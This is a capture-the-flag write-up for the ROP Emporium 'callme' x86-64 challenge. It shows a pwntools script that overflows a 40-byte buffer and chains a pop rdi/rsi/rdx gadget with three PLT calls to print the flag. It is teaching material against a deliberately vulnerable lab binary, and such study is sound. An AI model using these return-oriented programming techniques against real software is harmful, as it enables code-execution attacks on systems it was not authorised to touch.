---
title: "callme"
date: 2026-12-19
platform: "ropemporium.com"
category: "pwn"
difficulty: "Medium"
points: 60
arch: "x86-64"
format: "ELF"
time: "1 hr"
minutes: 60
tags: ["rop", "function chaining", "arguments"]
class: ["ROP"]
---
in this challenge, we are given quite a few files, here are all of them to be exact:
![screenshot](/img/crackmes/callme/000d41b2551484a623ab3b13ceef48bb.png)

`file callme`
![screenshot](/img/crackmes/callme/02007cd63329c5ecfeaae309fbc75c7d.png)

`checksec callme`
![screenshot](/img/crackmes/callme/7e56c6d165bb736e0a7da69d5e80671a.png)

Here is what we are prompted with when we launch the binary:
![screenshot](/img/crackmes/callme/4e9e77b5bb5930b7125df5c22b9b9ab4.png)

the challenge directly tells us in the description that we need to:

call `callme_one()` -> call `callme_two()` -> call `callme_three()`. Call those functions in that exact order each with the arguments `0xdeadbeef`, `0xcafebabe`, `0xd00dfood`. e.g. `callme_one(0xdeadbeef, 0xcafebabe, 0xd00df00d)` to print the flag.

We are also told we can ignore the .dat files and the encrypted flag, so after everything we are only left with `callme` and `libcallme.so`

First, let's find the offset that will crash the program so that we can start building our ROP chain:

![screenshot](/img/crackmes/callme/628e4c403366f9856200819092e218f4.png)

Our offset is 40 bytes, let's keep that in mind.

So, to start assembling out pwntools script, this is what we will do:

```python
#basics
from pwn import *
context.binary = elf = ELF('/home/sin/Downloads/callme/callme')
p = process(elf.path, cwd='/home/sin/Downloads/callme')   # run where the .so and .dat files live

#ROP chain building
rop = ROP(elf)
ret = rop.find_gadget(['ret'])[0]

#offset
offset = b'A' * 40
```

this is the first part of the script, literally just the basics that every pwntools script starts with, but one aspect, since we were given a `.so` library, we need to not only do `p = process(elf.path)`, but instead state a directory where both files live, so do `p = process(elf.path, cwd = '/home/sin/Downloads/callme')`

Next, let's start building the actual ROP chain with the required arguments

first, in ghidra I found this:
![screenshot](/img/crackmes/callme/4ec9025117a96548d3197278ac0ebcb2.png)

as named "Useful Function" those functions are the ones that we need to pass to be able to get the flag, so from that, let's get them in our pwntools script:

```python
first = elf.plt['callme_one']
second = elf.plt['callme_two']
third = elf.plt['callme_three']
```

"Why not search tho?" 
elf.search(b'callme_one') -> scans the binary for the text "callme_one" (the literal bytes c-a-l-l-m-e...). That finds a string, not code. Useless for calling a function.
elf.plt['callme_one'] -> gives you the address you jump to to run the function.


Okay so now that we have those functions in our script, we need to somehow put the required arguments in them, which are:
`callme_one(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)` as for example

so, let's find the `pop`'s, the x86-64 argument instruction follows such format:
1st argument - RDI
2nd argument - RSI
3rd argument - RDX

So let's pop exactly those instructions with a single line in that exact order

```python
pops = rop.find_gadget(['pop rdi', 'pop rsi', 'pop rdx', 'ret'])[0]   # one gadget that pops all three, then returns
```

perfect, now we have a one-liner that will pop those exact arguments in which we will be able to put our own values

so now lets assemble the "per function" payload and how we will organize it:

```python
one_func = p64(pops) + p64(0xdeadbeefdeadbeef) + p64(0xcafebabecafebabe) + p64(0xd00df00dd00df00d) + p64(first)
two_func = p64(pops) + p64(0xdeadbeefdeadbeef) + p64(0xcafebabecafebabe) + p64(0xd00df00dd00df00d) + p64(second)
thr_func = p64(pops) + p64(0xdeadbeefdeadbeef) + p64(0xcafebabecafebabe) + p64(0xd00df00dd00df00d) + p64(third)
```

load the registers first, then call the function — the function has to come last so the args are already set when it runs.

and for the final step, let's assemble our full payload to send to the program and receive our flag:

```python
payload = offset + p64(ret) + one_func + two_func + thr_func   # alignment nudge if it crashes

p.send(payload)
p.interactive()
```

and that wraps up our entire payload, to sum it all up:
1. we found the offset of the binary by crashing it with cyclic
2. we got the functions that need to be called in exact order from analyzing the program in ghidra
3. we got the `pop`'s in exact order so that we can put the arguments in a manner that the program expects
4. we assembled the per function payload with the arguments and the calls of the function itself
5. we built the final payload with an alignment nudge just in case (the alignment nudge is the `ret)
6. we get the flag:
![screenshot](/img/crackmes/callme/01bc19539e1f0474340728d310a6f9ce.png)
